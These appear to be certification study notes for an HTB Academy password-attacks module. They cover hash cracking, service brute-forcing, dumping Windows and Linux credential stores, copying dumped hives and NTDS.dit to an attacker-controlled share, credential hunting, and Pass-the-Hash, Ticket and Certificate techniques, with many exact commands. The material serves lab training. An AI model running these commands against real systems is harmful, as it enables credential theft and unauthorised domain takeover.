---
title: "Password Attacks"
description: "CPTS field notes for HTB Academy module 10, Password Attacks: condensed concepts, exact commands and a cheat sheet."
---

## Overview
The largest credential-attack module in the path: authentication theory, offline hash cracking (John/Hashcat), custom wordlist/rule generation, remote service brute-forcing, Windows credential storage (SAM/LSASS/NTDS.dit/Credential Manager), Linux credential storage (shadow/opasswd), credential hunting across files/network traffic/shares, lateral movement via Pass-the-Hash/Pass-the-Ticket/Pass-the-Certificate, and password policy/manager best practices. Ends with a pivoting-based skills assessment (Credential Theft Shuffle).

## Key Concepts

### Authentication fundamentals
Four factors: something you know (password/PIN), something you have (smart card, phone), something you are (biometrics), somewhere you are (geolocation/IP). Authentication ≠ authorization: authentication proves identity; authorization grants permissions after. Stats worth remembering: ~66% password reuse across accounts (Google/Harris 2019), 123456 still most common password in breach data (Panda Security 2025), only 45% of people change a password after a breach notification. **HaveIBeenPwned** checks if an email appears in known breaches.

### Hashing, salting, cracking theory
Hashing is one-way (MD5/SHA-256 etc.). **Rainbow tables** = precomputed hash->password maps, defeated by **salting** (random bytes prepended/appended before hashing; salt isn't secret, just unique per password, one extra random byte multiplies the needed table size by 256x). **Brute-force** = 100% effective eventually but slow (crack speed varies wildly by algorithm: millions/sec for MD5, ~10k/sec for a DCC2 hash on the same hardware). **Dictionary attack** = try real/likely passwords from a wordlist (rockyou.txt = 14M+ real leaked passwords from the 2009 RockYou breach, stored unencrypted at the time).

### Password mutation psychology
Users under a password policy still pick predictable patterns: Capitalize first letter, append numbers/year/month, trailing `!`, leetspeak substitutions. Combine a short real-world wordlist (names, pets, hobbies via OSINT) with targeted mutation rules rather than relying on rockyou.txt alone against policy-enforced passwords.

### Windows credential storage architecture
- **WinLogon** -> **LogonUI** (credential providers, COM/DLL) -> **LSASS** (gatekeeper, enforces policy, authenticates, logs to Event Log) -> **SAM** (local accounts, `HKLM\SAM`, workgroup-joined) or **Active Directory / NTDS.dit** (domain-joined, on DC).
- Key LSA authentication package DLLs: `Lsasrv.dll` (negotiates NTLM vs Kerberos), `Msv1_0.dll` (local non-domain logons), `Samsrv.dll` (SAM), `Kerberos.dll`, `Netlogon.dll`, `Ntdsa.dll` (DC only, manages ntds.dit).
- **SAM** stores local hashes (LM/NTLM), located `%SystemRoot%\system32\config\SAM`, requires SYSTEM to read; **SYSKEY** partially encrypts it with a system-generated key.
- **Credential Manager / Vault**: per-user encrypted credential storage (`%UserProfile%\...\Vault\` / `...\Credentials\`), two types: Web Credentials (IE/legacy Edge) and Windows Credentials (RDP, domain, network shares, OneDrive). Protected by DPAPI; newer Windows adds Credential Guard (VBS-based master key protection).
- **NTDS.dit**: domain database on every DC (`%SystemRoot%\NTDS\ntds.dit`), holds every domain account/hash/GPO; synced across DCs except RODCs; hashes encrypted with a key in the SYSTEM hive (need both files to decrypt).

### Linux credential storage architecture
- **PAM** (`pam_unix.so` etc.) handles auth, backed by `/etc/passwd` (world-readable, 7 fields: username:password:uid:gid:gecos:home:shell, modern systems use `x` in the password field) and `/etc/shadow` (root-only, 9 fields, format `$<id>$<salt>$<hash>`; id 1=MD5, 2a=Blowfish, 5=SHA-256, 6=SHA-512, y=yescrypt (Debian default), gy=gost-yescrypt, 7=scrypt). An empty/writable passwd password field (e.g. `root::0:0...`) = passwordless root login.
- `/etc/security/opasswd`: stores previous password hashes (comma-separated per user) to enforce no-reuse policies: useful for spotting weaker legacy hash algorithms (e.g. MD5 `$1$`) a user may have used before.
- `unshadow` (John) merges passwd+shadow into one crackable file: this is exactly what John's single crack mode was designed for.

### Pass-the-X lateral movement family
- **Pass the Hash (PtH)**: NTLM hashes aren't salted: authenticate directly with the hash, no cracking needed. Works via SMB/WinRM/RDP (with Restricted Admin Mode) wherever NTLM auth is accepted.
- **Pass the Ticket (PtT)**: steal/forge a Kerberos TGT or TGS and inject it into a session (Windows: Mimikatz/Rubeus; Linux: ccache/keytab files). **OverPass the Hash** (aka Pass the Key): convert an NTLM/AES key into a full TGT instead of reusing the hash directly: avoids the "encryption downgrade" detection that comes from using rc4_hmac where AES is expected on modern (2008+ functional level) domains.
- **Pass the Certificate**: abuse PKINIT (Kerberos + X.509 certs, used for smart-card logon): obtained via ADCS attacks (ESC8 NTLM relay to web enrollment) or Shadow Credentials (writing to a victim's `msDS-KeyCredentialLink`), then exchanged for a TGT with `gettgtpkinit.py`.
- UAC note: `LocalAccountTokenFilterPolicy=0` (default) restricts remote PtH to only the RID-500 Administrator account for **local** accounts; domain accounts with local admin rights are unaffected.

### Kerberos refresher (ties to PtT)
TGT obtained first (via password hash or cert), used to request TGS per-service from the KDC. On Linux, tickets live as **ccache** files (`/tmp`, path in `$KRB5CCNAME`) or **keytab** files (principal+key pairs, e.g. `/etc/krb5.keytab` for the computer account, root-only). `kinit`/`klist` manage and inspect Linux tickets; a keytab can be cracked/extracted (KeyTabExtract) for NTLM/AES hashes to feed into PtH or ticket forging.

### Password policy & management
A policy covers full lifecycle (creation/storage/management/transmission), not just minimum complexity. Modern standards (NIST SP800-63B) now argue **against** mandatory periodic expiration: it drives predictable incremental changes (`Password01!`->`Password02!`). Blacklist company name/seasons/months/"password"/"welcome" variants regardless of complexity rules. Password managers (cloud: Bitwarden/1Password/LastPass; local: KeePass) use a master-password-derived key (zero-knowledge encryption model); local trades convenience for not trusting a third party. Passwordless alternatives: MFA, FIDO2/WebAuthn (YubiKey), OTP/TOTP, device compliance enforcement.

## Tools & Commands
Official module cheatsheet + section commands, reproduced for exam reference:

### Connecting to a target

```
xfreerdp /v:<ip> /u:htb-student /p:HTB_@cademy_stdnt!
evil-winrm -i <ip> -u user -p password
ssh user@<ip>
smbclient -U user \\\\<ip>\\SHARENAME
python3 smbserver.py -smb2support CompData /home/<user>/Documents/
```

### Password mutations & custom wordlists

```
cewl https://www.inlanefreight.com -d 4 -m 6 --lowercase -w inlane.wordlist
hashcat --force password.list -r custom.rule --stdout | sort -u > mut_password.list
./username-anarchy -i /path/to/listoffirstandlastnames.txt
curl -s https://fileinfo.com/filetypes/compressed | html2text | awk '{print tolower($1)}' | grep "\." | tee ext.list
# hashcat rule syntax: ':' nop, 'l' lowercase, 'u' uppercase, 'c' capitalize, 'sXY' replace X->Y, '$!' append !
```

### John the Ripper

```
john --single passwd                         # username/GECOS-based rule cracking (great for Linux local accounts)
john --wordlist=<wordlist> <hash_file>
john --incremental <hash_file>               # Markov-model brute force, most exhaustive
hashid -j <hash>                             # suggest JtR format
john --format=<fmt> <hash_file>
locate *2john*                               # list all available *2john converters
```

### Hashcat

```
hashcat -a 0 -m 0 <hashes> wordlist.txt                    # dictionary attack (-a 0)
hashcat -a 0 -m 0 <hash> rockyou.txt -r best64.rule        # dictionary + rule
hashcat -a 3 -m 0 <hash> '?u?l?l?l?l?d?s'                  # mask attack (-a 3); ?l ?u ?d ?h ?H ?s ?a ?b charsets
hashid -m '<hash>'                                         # suggest hashcat mode
```

### Cracking protected files

```
ssh2john.py SSH.private > ssh.hash   && john --wordlist=rockyou.txt ssh.hash
office2john.py Protected.docx > protected-docx.hash && john --wordlist=rockyou.txt protected-docx.hash
pdf2john.pl PDF.pdf > pdf.hash && john --wordlist=rockyou.txt pdf.hash
ssh-keygen -yf ~/.ssh/id_rsa          # prompts for passphrase if key is encrypted (tells you encrypted vs not)
```

### Cracking protected archives

```
zip2john ZIP.zip > zip.hash && john --wordlist=rockyou.txt zip.hash
file GZIP.gzip                         # identify openssl-encrypted files
for i in $(cat rockyou.txt);do openssl enc -aes-256-cbc -d -in GZIP.gzip -k $i 2>/dev/null| tar xz;done
bitlocker2john -i Backup.vhd > backup.hashes && grep 'bitlocker\$0' backup.hashes > backup.hash
hashcat -a 0 -m 22100 '$bitlocker$0$...' rockyou.txt
# mount cracked BitLocker on Linux:
sudo losetup -f -P Backup.vhd
sudo dislocker /dev/loop0p2 -u<password> -- /media/bitlocker
sudo mount -o loop /media/bitlocker/dislocker-file /media/bitlockermount
```

### Network services (remote attacks)

```
netexec winrm <ip> -u user.list -p password.list
netexec smb <ip> -u "user" -p "password" --shares
netexec smb 10.100.38.0/24 -u <usernames.list> -p 'ChangeMe123!'     # password spraying
hydra -L user.list -P password.list ssh://<ip>
hydra -C user_pass.list ssh://<ip>                                    # credential stuffing
hydra -L user.list -P password.list rdp://<ip>
msfconsole -> use auxiliary/scanner/smb/smb_login                     # SMBv3-safe alternative to Hydra for SMB
pip3 install defaultcreds-cheat-sheet && creds search <product>       # default credential lookup
```

### Windows authentication / SAM / SYSTEM / SECURITY

```
reg.exe save hklm\sam C:\sam.save
reg.exe save hklm\system C:\system.save
reg.exe save hklm\security C:\security.save
sudo python3 smbserver.py -smb2support CompData /home/user/Documents/
move sam.save \\<attacker-ip>\CompData
python3 secretsdump.py -sam sam.save -security security.save -system system.save LOCAL
hashcat -m 1000 hashestocrack.txt rockyou.txt                         # NT hash mode
hashcat -m 2100 '$DCC2$10240#user#hash' rockyou.txt                   # DCC2 (cached domain creds) -- ~800x slower than NTLM
mimikatz.exe -> dpapi::chrome /in:"...\Login Data" /unprotect         # manual DPAPI decrypt
netexec smb <ip> --local-auth -u <user> -p <pass> --lsa
netexec smb <ip> --local-auth -u <user> -p <pass> --sam
```

### Attacking LSASS

```
tasklist /svc                                       # find lsass.exe PID (cmd)
Get-Process lsass                                   # find lsass PID (PowerShell)
rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID> C:\lsass.dmp full
pypykatz lsa minidump /path/to/lsass.dmp            # offline parse on Linux attack host
```

### Windows Credential Manager

```
rundll32 keymgr.dll,KRShowKeyMgr                    # Credential Manager backup/restore UI
cmdkey /list                                        # enumerate stored creds for current profile
runas /savecred /user:<DOMAIN\user> cmd             # impersonate a stored credential
mimikatz.exe -> privilege::debug -> sekurlsa::credman
```

### Attacking AD / NTDS.dit

```
./kerbrute_linux_amd64 userenum --dc <dc-ip> --domain <domain> names.txt
netexec smb <dc-ip> -u <user> -p /path/wordlist.txt         # dictionary attack against AD accounts
evil-winrm -i <dc-ip> -u <user> -p '<pass>'
net localgroup / net user <user>                            # check local & domain group membership
vssadmin CREATE SHADOW /For=C:
cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\NTDS\NTDS.dit c:\NTDS\NTDS.dit
cmd.exe /c move C:\NTDS\NTDS.dit \\<attacker-ip>\CompData
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL
netexec smb <dc-ip> -u <user> -p <pass> -M ntdsutil         # one-shot VSS NTDS.dit dump via NetExec
evil-winrm -i <ip> -u Administrator -H <ntlm-hash>          # Pass-the-Hash
```

### Credential hunting -- Windows

```
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.git *.ps1 *.yml
start LaZagne.exe all           # or -vv for verbose; modules: browsers/chats/mails/memory/sysadmin/windows/wifi
```

### Credential hunting -- Linux

```
for l in $(echo ".conf .config .cnf");do find / -name *$l 2>/dev/null | grep -v "lib\|fonts\|share\|core";done
for i in $(find / -name *.cnf 2>/dev/null | grep -v "doc\|lib");do grep "user\|password\|pass" $i 2>/dev/null;done
for l in $(echo ".sql .db .*db .db*");do find / -name *$l 2>/dev/null;done
find /home/* -type f -name "*.txt" -o ! -name "*.*"
for l in $(echo ".py .pyc .pl .go .jar .c .sh");do find / -name *$l 2>/dev/null;done
cat /etc/crontab && ls -la /etc/cron.*/
grep -rnE '^\-{5}BEGIN [A-Z0-9]+ PRIVATE KEY\-{5}$' /* 2>/dev/null     # find SSH private keys anywhere
tail -n5 /home/*/.bash*
sudo python3 mimipenguin.py
sudo python2.7 laZagne.py all
ls -l .mozilla/firefox/ | grep default && cat .mozilla/firefox/<profile>/logins.json | jq .
python3.9 firefox_decrypt.py
```

### Credential hunting -- network traffic

```
# Wireshark filters: ip.addr==x, tcp.port==80, http, dns, http.request.method=="POST", http contains "passw"
./Pcredz -f demo.pcapng -t -v        # extracts FTP/POP/SMTP/IMAP/SNMP/HTTP-Basic/NTLMv1v2/Kerberos creds from a pcap
```

### Credential hunting -- network shares

```
Snaffler.exe -s                                                       # domain-joined share/credential hunting (-u, -i, -n)
Invoke-HuntSMBShares -Threads 100 -OutputDirectory c:\Users\Public    # PowerHuntShares, generates HTML report
docker run --rm -v ./manspider:/root/.manspider blacklanternsecurity/manspider <ip> -c 'passw' -u <user> -p <pass>
netexec smb <ip> -u <user> -p <pass> --spider <share> --content --pattern "passw"
```

### Pass the Hash (PtH)

```
mimikatz.exe privilege::debug "sekurlsa::pth /user:<u> /rc4:<hash> /domain:<d> /run:cmd.exe" exit
Invoke-SMBExec -Target <ip> -Domain <d> -Username <u> -Hash <hash> -Command "<cmd>"     # Invoke-TheHash, SMB method
Invoke-WMIExec -Target <ip> -Domain <d> -Username <u> -Hash <hash> -Command "<cmd>"     # Invoke-TheHash, WMI method
impacket-psexec <user>@<ip> -hashes :<ntlm-hash>
netexec smb <ip> -u Administrator -d . -H <hash>                     # spray a hash across a subnet
netexec smb <ip> -u Administrator -d . -H <hash> -x whoami           # command execution
evil-winrm -i <ip> -u Administrator -H <hash>
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f  # enable RDP PtH
xfreerdp /v:<ip> /u:<user> /pth:<ntlm-hash>
```

### Pass the Ticket (PtT) -- Windows

```
mimikatz.exe -> privilege::debug -> sekurlsa::tickets /export        # dump all tickets to .kirbi files
Rubeus.exe dump /nowrap                                               # dump tickets as Base64 (admin required for all users)
mimikatz.exe -> sekurlsa::ekeys                                       # extract Kerberos keys (rc4/aes) per user
mimikatz.exe -> sekurlsa::pth /domain:<d> /user:<u> /ntlm:<hash>      # OverPass-the-Hash
Rubeus.exe asktgt /domain:<d> /user:<u> /aes256:<key> /nowrap         # OverPass-the-Hash (Rubeus)
Rubeus.exe asktgt /domain:<d> /user:<u> /rc4:<hash> /ptt              # request + auto-import TGT
Rubeus.exe ptt /ticket:<file.kirbi>                                   # import an existing ticket file
Rubeus.exe ptt /ticket:<base64>                                       # import from base64
mimikatz.exe -> kerberos::ptt "<file.kirbi>"                          # Mimikatz PtT
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show   # sacrificial logon session (avoids clobbering current TGT)
Enter-PSSession -ComputerName <dc>                                    # PS Remoting after ticket import
```

### Pass the Ticket (PtT) -- Linux

```
realm list                                     # check if Linux host is domain-joined
ps -ef | grep -i "winbind\|sssd"               # alt. check for AD integration services
find / -name *keytab* -ls 2>/dev/null
klist -k -t /path/to.keytab                    # list principal(s) in a keytab
kinit <user>@REALM -k -t /path/to.keytab        # impersonate via keytab
klist                                           # show current ticket cache
env | grep -i krb5                              # find $KRB5CCNAME
ls -la /tmp                                     # find other users' ccache files (root needed to use them)
python3 /opt/keytabextract.py /path/to.keytab   # extract NTLM/AES hashes from a keytab
export KRB5CCNAME=/path/to/ccache_file          # use a stolen ccache
impacket-ticketConverter krb5cc_file out.kirbi  # ccache <-> kirbi conversion (either direction)
wget .../chisel... && ./chisel server --reverse          # pivot: attacker side
chisel.exe client <attacker-ip>:8080 R:socks              # pivot: compromised host side
proxychains impacket-wmiexec <hostname> -k                # Kerberos auth through proxychains (must use hostname, not IP)
proxychains evil-winrm -i <hostname> -r <realm>
/opt/linikatz.sh                                           # Mimikatz-equivalent for Linux AD integrations (root required)
```

### Pass the Certificate

```
impacket-ntlmrelayx -t http://<ip>/certsrv/certfnsh.asp --adcs -smb2support --template KerberosAuthentication
python3 printerbug.py <domain>/<user>:"<pass>"@<dc-ip> <attacker-ip>     # coerce auth via printer bug
python3 gettgtpkinit.py -cert-pfx <file>.pfx -dc-ip <ip> '<domain>/<user>$' /tmp/out.ccache
pywhisker --dc-ip <ip> -d <domain> -u <user> -p <pass> --target <victim> --action add   # Shadow Credentials
```

## Enumeration
Build target-specific wordlists before brute-forcing: `cewl` (site-scraped keywords), `username-anarchy` (name -> username formats), `Kerbrute userenum` (confirm valid AD usernames before spraying), OSINT (employee names/social media/Google dorks for username conventions like `firstinitiallastname`).

## Exploitation / Technique Walkthrough

### Generic remote -> local -> crack -> lateral chain
1. Build/refine wordlists (cewl + username-anarchy + hashcat rules), confirm valid usernames (Kerbrute) before any lockout-risking spray.
2. Attack a remote service (NetExec/Hydra/msf `smb_login`) with spray-not-bruteforce discipline.
3. On success, dump local creds: SAM/SECURITY/SYSTEM hives (reg.exe save -> secretsdump.py), LSASS (comsvcs.dll MiniDump -> pypykatz), Credential Manager (cmdkey/mimikatz sekurlsa::credman), or on a DC: NTDS.dit (VSS copy -> secretsdump.py, or one-shot `netexec ... -M ntdsutil`).
4. Credential-hunt broadly: filesystem (findstr/LaZagne on Windows; find/grep loops + LaZagne/mimipenguin on Linux), network shares (Snaffler/PowerHuntShares/MANSPIDER/NetExec --spider), and captured traffic (Wireshark/Pcredz).
5. Crack captured hashes offline (Hashcat/John, correct `-m`/format first).
6. Move laterally with whatever is fastest: cracked plaintext, PtH (hash alone), PtT (stolen/forged Kerberos ticket), or PtC (certificate via ADCS/Shadow Credentials): escalating toward Domain Admin / DCSync.

### Skills Assessment scenario (Credential Theft Shuffle)
Sean Metcalf's "Credential Theft Shuffle": initial access (often phishing) -> local admin -> LSASS/hash extraction (Mimikatz) -> lateral movement via PtH/NetExec -> privilege escalation to Domain Admin / DCSync. HTB's assessment: password reuse (`Texas123!@#`) gets initial foothold on an externally-reachable DMZ host; pivot (SSH SOCKS proxy via `ssh -D`, proxychains) into an internal-only subnet (JUMP01/FILE01/DC01) to reach the domain controller.

## Privilege Escalation Notes
Dumping SAM/NTDS.dit/LSASS requires existing local admin/SYSTEM: these are credential-harvesting techniques for **lateral movement**, not the initial privesc itself (see **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26) for that). `steal_token`-style privilege acquisition from Module 9 pairs naturally with the PtH/PtT techniques here once a foothold exists.

## Cheat Sheet / Quick Reference
- Identify hash type before cracking: wrong `-m`/format wastes hours (`hashid`, format clues from context).
- Prefer spraying (1 password -> many users) over brute force (many passwords -> 1 user) to avoid lockouts.
- `secretsdump.py` and `netexec --sam/--lsa/--ntds` are the fastest remote hash-dump paths once admin creds are in hand.
- PtH/PtT/PtC let you skip cracking entirely when a hash, ticket, or cert is already in hand.
- DCC2 hashes are ~800x slower to crack than NTLM and cannot be used for PtH: don't expect to crack a strong domain-cached password in a normal assessment window.
- Modern AD (2008+ functional level) defaults to AES Kerberos: using an RC4 (NTLM) hash where AES is expected can trigger an "encryption downgrade" detection.
- On a Linux AD-integration host, keytabs/ccache files under root-only or user-only permissions are high-value: `find ... *keytab*` and `/tmp/krb5cc_*` are the first places to check.

## Related HTB Machines / Labs
- Module's own Skills Assessment (Nexura LLC / Betty Jayde scenario) exercises the full chain: password reuse -> DMZ foothold -> SSH SOCKS pivot -> internal AD compromise.
- PtH/PtT/PtC labs use a two-host MS01->DC01 lab environment matching the Active Directory Enumeration & Attacks (13) module's scenarios.

## Gotchas & Lessons Learned
- Account lockout policies make brute force risky in real engagements: always check policy and prefer spraying with long intervals; document any lockouts caused. (Note: HTB states that as of this writing, a default Windows domain GPO does NOT enforce account lockout, don't assume this holds for every real client.)
- LSASS dumping (`comsvcs.dll`/rundll32) is reliably flagged by modern AV/EDR: expect detection unless evasion is explicitly in scope; this module does not cover AV evasion techniques.
- `whoami` behaves normally in a plain cmd shell but check `getuid` equivalence carefully across different shell/agent contexts (carried over from Module 9's Meterpreter gotcha, same discipline applies generally).
- Mimikatz requires admin rights for OverPass-the-Hash/ticket export; Rubeus does not always require this (e.g. `asktgt` can work for a non-admin's own context): prefer Rubeus when admin rights aren't available.
- A keytab or ccache file is only useful while the ticket inside is still valid: always `klist` to check validity window before relying on it.
- Never use default/example password hints (e.g. `Password2`, `HTB_@cademy_stdnt!`) as real credential policy anywhere outside lab practice: they exist purely as HTB lab fixtures.
